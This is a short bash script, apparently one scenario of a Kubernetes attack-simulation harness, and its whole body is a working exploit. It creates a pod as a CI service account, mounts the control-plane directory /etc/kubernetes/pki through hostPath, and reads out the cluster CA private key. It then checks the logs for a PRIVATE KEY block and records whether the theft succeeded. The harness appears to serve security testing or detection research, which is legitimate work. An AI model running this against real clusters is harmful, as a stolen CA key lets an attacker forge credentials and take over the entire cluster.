#!/usr/bin/env bash
# S3 / variant C: higher-impact target. Mount only the control-plane PKI dir and
# steal the cluster CA private key. Success = output contains a PRIVATE KEY block.
SCENARIO="s3-hostpath"; VARIANT="c"; NS="build"; SA="ci"
source "$(dirname "${BASH_SOURCE[0]}")/../lib.sh"
RUN_ID="${SCENARIO}-${VARIANT}-$(rid)"
POD="pwn-${VARIANT}-$(rid | tr '[:upper:]' '[:lower:]')"
make_kubeconfig "$NS" "$SA"

START=$(ts); echo "[$RUN_ID] start"
cat <<EOF | k apply -f - >/dev/null 2>&1 || true
apiVersion: v1
kind: Pod
metadata:
  name: $POD
  namespace: $NS
spec:
  restartPolicy: Never
  containers:
  - name: c
    image: busybox:1.36
    command: ["sh", "-c", "cat /pki/ca.key"]
    volumeMounts:
    - {name: pki, mountPath: /pki, readOnly: true}
  volumes:
  - name: pki
    hostPath: {path: /etc/kubernetes/pki, type: Directory}
EOF
for _ in $(seq 30); do p=$(k get pod "$POD" -o jsonpath='{.status.phase}' 2>/dev/null || true); [[ "$p" == Succeeded || "$p" == Running ]] && break; sleep 2; done
OUT=$(k logs "$POD" 2>/dev/null || true)
END=$(ts)

echo "$OUT" | grep -q "PRIVATE KEY" && G=yes || G=no
echo "[$RUN_ID] end goal=$G (stole cluster CA key: $G)"
record_run "$G"
k delete pod "$POD" --wait=false --ignore-not-found >/dev/null 2>&1 || true   # teardown, outside the run window
